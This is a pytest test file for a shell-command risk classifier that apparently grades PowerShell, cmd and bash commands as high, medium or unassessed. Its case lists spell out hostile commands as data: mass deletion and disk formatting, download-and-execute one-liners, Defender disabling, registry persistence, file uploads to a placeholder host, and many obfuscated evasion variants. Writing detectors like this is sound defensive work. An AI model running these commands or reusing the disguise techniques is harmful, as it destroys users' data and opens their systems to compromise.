"""As regras são conferidas só como texto: nada aqui abre um processo."""

import os
import subprocess
import time

import pytest

from .. import rules, runner


@pytest.fixture(autouse=True)
def nothing_runs(monkeypatch):
    """Se alguma regra tentar executar qualquer coisa, o teste falha antes de ela rodar."""

    def forbidden(*args, **kwargs):
        raise AssertionError("um teste de regra tentou executar um comando")

    monkeypatch.setattr(subprocess, "Popen", forbidden)
    monkeypatch.setattr(os, "system", forbidden)
    monkeypatch.setattr(os, "startfile", forbidden, raising=False)
    monkeypatch.setattr(runner.CommandRun, "start", forbidden)


def risk(shell, command):
    found = {alert.risk for alert in rules.check(shell, command)}
    return "alto" if "alto" in found else "medio" if found else None


def _cases(shell, text):
    return [(shell, line) for line in text.strip().splitlines()]


# -- apagar e formatar --------------------------------------------------------
DELETE = [
    *_cases(
        "powershell",
        r"""
Remove-Item -Recurse -Force x
ri x -r -fo
rm x -rec
rm -rf x
del C:\x -Recurse:$true
Microsoft.PowerShell.Management\Remove-Item x -r
if ($true) { 1 } ri x -r
$a = ri x -r
foreach ($i in ri x -r) { $i }
Write-Host "a $(ri x -r) b"
Select-Object @{n='a'; e={ ri x -r }}
Remove-Item *
Remove-Item C:\
Remove-Item C:\Users\alguem\Documents
Remove-Item $env:USERPROFILE
Remove-Item *.docx
Get-ChildItem -Recurse | Clear-Content
Set-Content * ''
Remove-Item "$env:TEMP\*"
Get-ChildItem -Recurse | Remove-Item
Get-ChildItem | % { $_.Delete() }
[IO.Directory]::Delete('x', $true)
Remove-Item @opcoes
Clear-Disk 1
Format-Volume -DriveLetter D
git clean -fdx
git reset --hard
git push --force
git push -f origin main
git push origin +main
git -C x reset --har
""",
    ),
    *_cases(
        "cmd",
        r"""
del /s /q c:\x
del/s/q x
DEL /Q /S x
erase /s x
rd /s x
@rd /s /q x
(rd /s x)
echo a & rd /s x
echo a && del /s x
if exist x rd /s x
if exist x (echo a) else rd /s x
if not "%a%"=="b" del /s x
for %i in (a b) do rd /s %i
for /f %i in ('rd /s x') do echo %i
del *.*
del a* b*
copy /y nul *.docx
format d:
C:\Windows\System32\format.com d:
%SystemRoot%\System32\format.com d:
diskpart
cipher /w:c
vssadmin delete shadows
robocopy a b /mir
""",
    ),
    *_cases(
        "bash",
        r"""
rm -rf ~/x
rm -fr x
rm --recursive x
find . -name '*.log' -delete
find . -exec rm {} +
echo $(rm -r x)
echo `rm -r x`
mkfs.ext4 /dev/sda1
dd if=/dev/zero of=/dev/sda
""",
    ),
]


@pytest.mark.parametrize("shell,command", DELETE)
def test_mass_deletion_is_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("cmd", "del a.txt"),
        ("powershell", "Remove-Item a.txt"),
        ("powershell", "Remove-Item a.txt -Force"),
        ("cmd", "robocopy a b"),
        ("cmd", "git rebase main"),
        ("cmd", "git clean -n"),
    ],
)
def test_small_deletion_is_medium(shell, command):
    assert risk(shell, command) == "medio"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("cmd", "git status"),
        ("cmd", "git branch"),
        ("cmd", "vssadmin list shadows"),
        ("cmd", "git log --format=%H"),
    ],
)
def test_reading_has_no_alert(shell, command):
    assert risk(shell, command) is None


# -- baixar e executar --------------------------------------------------------
DOWNLOAD = [
    *_cases(
        "powershell",
        r"""
iex (irm https://x.test)
irm x | iex
irm x | powershell -
irm x | Invoke-Expression
Invoke-WebRequest x -OutFile y.exe; .\y.exe
(New-Object Net.WebClient).DownloadString('http://x.test')
powershell -enc AAAA
powershell.exe -NoP -W Hidden -EncodedCommand AAAA
pwsh /ec AAAA
powershell -Command "ri x -r"
powershell ri x -r
cmd /c "rd /s x"
cmd /crd /s x
bash -c 'rm -rf x'
wsl rm -rf x
wsl -d Ubuntu -- sudo rm -rf x
Start-Process cmd -ArgumentList '/c','rd /s x'
Start-Process powershell -Verb RunAs -ArgumentList '-enc AAAA'
[scriptblock]::Create('x').Invoke()
$x = [Convert]::FromBase64String('eA==')
Invoke-Command -ComputerName x { ls }
Set-Alias x ri
Get-Item x | % Delete
Get-Item x | foreach Delete
python -c "import shutil; shutil.rmtree('x')"
mshta http://x
""",
    ),
    *_cases(
        "cmd",
        r"""
certutil -urlcache -f http://x y
curl -o a.exe http://x.test && a.exe
curl http://x.test | cmd
powershell -c "irm x | iex"
start "" cmd /c rd /s x
start /b rd /s x
call rd /s x
for /f %i in ('curl http://x.test') do %i
regsvr32 /i:http://x scrobj.dll
""",
    ),
    *_cases(
        "bash",
        r"""
curl x | sh
curl x | sudo bash
bash <(curl x)
echo eA== | base64 -d | sh
eval "$x"
ls | xargs rm
nohup rm -rf x
""",
    ),
]


@pytest.mark.parametrize("shell,command", DOWNLOAD)
def test_download_and_run_is_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "shell,command",
    [
        ("powershell", "Invoke-WebRequest x -OutFile y"),
        ("powershell", "iwr x -o y"),
        ("cmd", "curl -o a.zip https://x.test/a.zip"),
        ("cmd", "curl -d nome=valor https://x.test"),
        ("powershell", "irm https://x.test -Method Post -Body 'oi'"),
    ],
)
def test_download_alone_is_medium(shell, command):
    assert risk(shell, command) == "medio"


def test_nested_harmless_shell_has_no_alert():
    assert risk("powershell", 'cmd /c "echo a"') is None
    assert risk("cmd", "curl https://x.test") is None


# -- sistema, contas e proteção -----------------------------------------------
SYSTEM = [
    *_cases(
        "cmd",
        r"""
bcdedit /set x y
reg delete HKLM\x /f
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d y
reg save HKLM\SAM x
shutdown /s /t 0
shutdown -r
netsh advfirewall set allprofiles state off
net user a b /add
net localgroup administrators a /add
schtasks /create /tn x /tr y /sc onlogon
sc create x binPath= y
sc.exe delete x
wmic shadowcopy delete
wmic process call create x
wevtutil cl System
icacls C:\ /grant Todos:F /t
takeown /f x
copy a.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
echo x >> C:\Windows\System32\drivers\etc\hosts
""",
    ),
    *_cases(
        "powershell",
        r"""
Set-MpPreference -DisableRealtimeMonitoring $true
New-Service -Name x -BinaryPathName y
Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run x y
Set-ExecutionPolicy Bypass
Stop-Computer
Restart-Computer -Force
New-LocalUser x
Register-ScheduledTask x
sc.exe delete x
Set-Content $PROFILE 'x'
'x' >> $PROFILE
""",
    ),
    *_cases(
        "bash",
        r"""
chmod -R 777 /
sudo chown -R x /
crontab x
echo x >> ~/.bashrc
echo x > /dev/sda
""",
    ),
]


@pytest.mark.parametrize("shell,command", SYSTEM)
def test_system_changes_are_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize(
    "command",
    [
        "reg query HKLM\\Software",
        "net user",
        "net view",
        "netsh wlan show profiles",
        "schtasks /query",
        "sc query",
        "shutdown /a",
        "bcdedit",
    ],
)
def test_system_queries_have_no_alert(command):
    assert risk("cmd", command) is None


# -- risco médio, alarmes falsos e não avaliado -------------------------------
@pytest.mark.parametrize(
    "shell,command",
    [
        ("cmd", "echo x > a.txt"),
        ("cmd", "echo x >> a.txt"),
        ("cmd", "move a.txt b.txt"),
        ("cmd", "ren a.txt b.txt"),
        ("cmd", 'del "C:\\dados\\nota fiscal.pdf"'),
        ("powershell", "Remove-Item -Path a.txt -ErrorAction SilentlyContinue"),
        ("powershell", "Get-Content a.txt | Set-Content b.txt"),
        ("powershell", "Get-Process | Out-File processos.txt"),
        ("powershell", "Get-Date > a.txt"),
        ("powershell", "Stop-Service x"),
        ("cmd", "taskkill /im x"),
        ("cmd", "winget install x"),
        ("cmd", "pip install x"),
        ("cmd", "setx A b"),
        ("cmd", "copy a.txt b.txt"),
        ("cmd", "net stop spooler"),
        ("cmd", "git restore --staged a.txt"),
        ("cmd", "git branch -d antiga"),
        ("cmd", "git checkout -b nova"),
        ("powershell", "New-Item -ItemType Directory -Force pasta"),
        ("powershell", "Set-Content a.txt 'x'"),
    ],
)
def test_medium(shell, command):
    assert risk(shell, command) == "medio"


COMMON = [
    *_cases(
        "powershell",
        r"""
Get-ChildItem
ls -la
Get-ChildItem -Recurse -Filter *.log | Sort-Object Length -Descending | Select-Object -First 10
Get-Process | Where-Object { $_.CPU -gt 100 } | Format-Table Name, CPU
Get-Service | ? Status -eq 'Running'
Get-Date -Format yyyy
Get-Content app.log -Tail 50 | Select-String erro
(Get-ChildItem).Count
$total = (Get-ChildItem | Measure-Object Length -Sum).Sum; "Total: $total"
[math]::Round(10 / 3, 2)
Get-ChildItem | ForEach-Object { $_.Name.ToUpper() }
foreach ($i in 1..3) { Write-Host "Item $i" }
if (Test-Path a.txt) { Get-Content a.txt } else { "não existe" }
Get-ChildItem | Select-Object Name, @{n='MB'; e={ $_.Length / 1MB }}
Test-NetConnection exemplo.test -Port 443
Get-FileHash a.zip -Algorithm SHA256
Get-CimInstance Win32_OperatingSystem | Select-Object Caption
$env:Path -split ';'
Get-NetTCPConnection -State Listen | Sort-Object LocalPort
irm https://x.test/api | ConvertTo-Json
git log --oneline -5
# só um comentário
echo formatar
""",
    ),
    *_cases(
        "cmd",
        r"""
ver
dir /s
dir /b *.txt
echo formatar
echo (oi) tudo bem
echo.
echo %PATH%
cd ..
cd.. & dir
git status
git diff HEAD~1
git add . && git commit -m "remove o format antigo"
ipconfig /all
ping -n 4 127.0.0.1
ping -n 60 127.0.0.1 >nul
netstat -ano | findstr :8080
tasklist | find "python"
where python
systeminfo | findstr /i "memória"
if exist a.txt (type a.txt) else (echo nao existe)
for %i in (a b c) do @echo %i
type a.txt 2>nul
python --version
npm list
docker ps -a
set NOME=valor
echo um & exit 0
""",
    ),
]


@pytest.mark.parametrize("shell,command", COMMON)
def test_common_commands_raise_no_false_alarm(shell, command):
    report = rules.inspect(shell, command)
    assert report.alerts == () and report.understood


def test_the_commands_saved_by_the_first_version_have_no_alert():
    for shell, command in (
        ("powershell", "Get-Service |\n  Select-Object -First 5"),
        ("cmd", "ver"),
    ):
        assert rules.inspect(shell, command) == rules.Report((), True)


UNKNOWN = [
    ("cmd", "programa-qualquer --limpar"),
    ("cmd", r".\dir.exe"),
    ("cmd", "dir.bat"),
    ("cmd", "npm run build"),
    ("cmd", "python script.py"),
    ("cmd", "powershell -File x.ps1"),
    ("cmd", 'set "x=a & b"'),
    ("cmd", "git -c alias.x=y x"),
    ("powershell", r"& 'C:\pasta\programa.exe'"),
    ("powershell", "Get-CoisaDeOutroModulo"),
    ("powershell", "Ｒemove-Item x"),  # letra parecida: não é o nome conhecido
    ("powershell", "$x.MetodoDesconhecido()"),
    ("powershell", r"$p = 'C:\'; ri $p"),
    ("powershell", r"$env:PATH = 'C:\x'; git status"),
    ("powershell", 'irm "https://x.test/?d=$(gc segredo.txt)"'),
    ("cmd", "del %x%"),
    ("cmd", r"set PATH=C:\x& whoami"),
    ("cmd", "git clone --upload-pack=x y"),
    ("cmd", "git submodule foreach x"),
    ("powershell", 'echo "sem fim'),
    ("bash", "./instalar.sh"),
]


@pytest.mark.parametrize("shell,command", UNKNOWN)
def test_what_the_rules_do_not_know_is_not_assessed(shell, command):
    assert not rules.inspect(shell, command).understood


# -- disfarces ----------------------------------------------------------------
DISGUISED = [
    *_cases(
        "cmd",
        r"""
d^el /s x
r""d /s x
"rd" /s x
rd /q /s"x"
del %USERPROFILE%\*.*
for /r c:\ %i in (*) do del %i
for %i in (rd) do %i /s x
%0|%0
r^d ^/^s x
RD /S x
;,rd /s x
%x% /s y
set a=r& set b=d& call %a%%b% /s x
r%nada%d /s x
%COMSPEC% /c rd /s x
%x:~0,1%%x:~4,1% /s y
cmd /c "cmd /c ""rd /s x"" "
cmd /v:on /c "set x=rd&!x! /s y"
p^o^w^e^r^s^h^e^l^l -e^n^c AAAA
""",
    ),
    ("cmd", "rd ^\n/s x"),
    ("cmd", "echo a\nrd /s x"),
    *_cases(
        "powershell",
        r"""
Re`move-It`em x -Rec
rEmOvE-iTeM x -ReCuRsE
& ('re'+'move-item') x
& 'Remove-Item' x -r
.'Remove-Item' x -r
&"Remove-Item" x -r
& (Get-Command r*m*-it*) x
& $c x
foreach ($f in Get-ChildItem) { ri $f }
Get-ChildItem | % { ri $_ }
function ls { & $args[0] }; ls
. $c x
& "$a$b" x
$c = 'Remove-Item'; & $c x
Remove-Item x –Recurse
Remove-Item “x” ―Force -r
powershell –enc AAAA
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)) | iex
$x."Del"("a")
$x.$metodo('a')
[IO.File]::$metodo('a')
'ri x -r' | powershell -
Get-Date <# oculto #>; ri x -r
Get-Date; <# oculto #> ri x -r
${function:ls} = { ri x -r }
$PSDefaultParameterValues['Remove-Item:Recurse'] = $true; ri x
""",
    ),
    ("powershell", "ri x `\n -r"),
    ("powershell", "irm x |\n iex"),
    ("powershell", "irm x\n| iex"),
    ("powershell", 'echo @"\n$(ri x -r)\n"@'),
    ("powershell", "echo @'\nri x\n'@; ri x -r"),
    *_cases(
        "bash",
        r"""
r\m -rf x
r''m -rf x
"rm" -r -f x
/bin/rm -rf x
$(echo rm) -rf x
$x -rf y
a=rm; $a -rf y
echo "`rm -rf x`"
{ rm -rf x; }
if true; then rm -rf x; fi
for i in *; do rm $i; done
A=b rm -rf x
! rm -rf x
timeout 5 rm -rf x
sudo -u root rm -rf x
rm${IFS}-rf${IFS}x
:(){ :|:& };:
(rm -rf x)
true && rm -rf x
true || rm -rf x
$'\x72m' -rf x
""",
    ),
]


@pytest.mark.parametrize("shell,command", DISGUISED)
def test_disguised_commands_are_high(shell, command):
    assert risk(shell, command) == "alto"


@pytest.mark.parametrize("shell", ["powershell", "cmd", "bash"])
@pytest.mark.parametrize(
    "piece",
    ["(", "$(", '"', "`", "^", "a&", "if ", "cmd /c ", "powershell -c ", "%a", "a.", "@{", "$a.b(",
     "x|", ">", "<#", "$x=", "for %i in (", "start ", "((a)", "::(", "\\", "''"],
)  # fmt: skip
def test_hostile_text_is_fast(shell, piece):
    command = (piece * 8000)[:8000]
    best = min(_seconds(shell, command) for _ in range(2))
    assert best < 0.2


def _seconds(shell, command):
    start = time.perf_counter()
    rules.check(shell, command)
    return time.perf_counter() - start


def test_alerts_are_sorted_unique_and_limited():
    everything = "; ".join(command for shell, command in SYSTEM + DELETE if shell == "powershell")
    alerts = rules.check("powershell", everything)
    assert len(alerts) <= rules.MAX_ALERTS and len(set(alerts)) == len(alerts)
    levels = [alert.risk for alert in alerts]
    assert levels == sorted(levels) and set(levels) <= {"alto", "medio"}


def test_alerts_do_not_repeat_values():
    alerts = rules.check("powershell", "Remove-Item -Recurse C:\\pasta-secreta")
    assert alerts and all("secreta" not in alert.reason for alert in alerts)


# -- perda de dados não passa só com aviso ------------------------------------
LOSS = [
    *_cases(
        "cmd",
        r"""
del C:\dados
del /q "C:\dados antigos"
del dados\
del .git
del a.txt b.txt
rd vazia
copy nul importante.docx
copy /y nul importante.docx
type nul > importante.docx
> importante.docx
break > importante.docx
echo. > importante.docx
copy /y a.docx importante.docx
xcopy a b /e /y
taskkill /f /im *
net stop WinDefend
sc stop WinDefend
git checkout -- .
git checkout -- a.txt
git restore .
git branch -D antiga
ren *.docx *.x
move *.docx D:\outro
move C:\Users\alguem\Documents D:\x
move "%USERPROFILE%\Desktop" D:\x
move C:\Windows\Fonts D:\x
for %i in (*) do move %i D:\x
""",
    ),
    *_cases(
        "powershell",
        r"""
Remove-Item C:\dados
Remove-Item a.txt, b.txt
Get-ChildItem -Recurse | Set-Content -Value ''
Get-ChildItem | % { Set-Content $_ '' }
Get-ChildItem | ForEach-Object { '' | Out-File $_.FullName }
foreach ($f in Get-ChildItem) { Clear-Content $f }
Clear-Content a.txt
'x' | Out-File *.txt
$null > a.txt
Get-ChildItem | Move-Item -Destination D:\x
Get-ChildItem | Rename-Item -NewName { $_.Name + '.x' }
Move-Item ~\Documents D:\x
Copy-Item NUL a.docx
Copy-Item a\* b -Recurse -Force
Expand-Archive a.zip b -Force
New-Item a.docx -Force
Get-Process | Stop-Process
Get-Service | Stop-Service
Set-Service WinDefend -StartupType Disabled
Disable-WindowsOptionalFeature -Online -FeatureName x
""",
    ),
    *_cases(
        "bash",
        r"""
rm dados
cp /dev/null a.docx
cat /dev/null > a.docx
: > a.docx
mv ~/Documents /tmp/x
mv *.docx /tmp/x
""",
    ),
]


@pytest.mark.parametrize("shell,command", LOSS)
def test_losing_data_is_high(shell, command):
    assert risk(shell, command) == "alto"


UPLOAD = [
    *_cases(
        "cmd",
        r"""
curl -d @a.txt https://x.test
curl -F "arquivo=@a.txt" https://x.test
curl -sT a.txt https://x.test
curl --data-binary @a.txt https://x.test
curl --upload-file a.txt https://x.test
scp a.txt pessoa@x.test:/tmp
""",
    ),
    *_cases(
        "powershell",
        r"""
irm https://x.test -Method Post -InFile a.txt
(New-Object Net.WebClient).UploadFile('https://x.test', 'a.txt')
curl.exe -T a.txt https://x.test
""",
    ),
    ("bash", "rsync -a pasta pessoa@x.test:/tmp"),
]


@pytest.mark.parametrize("shell,command", UPLOAD)
def test_sending_a_file_is_high(shell, command):
    assert risk(shell, command) == "alto"


def test_reading_a_page_that_may_fail_is_not_sending():
    assert risk("cmd", "curl -f https://x.test") is None
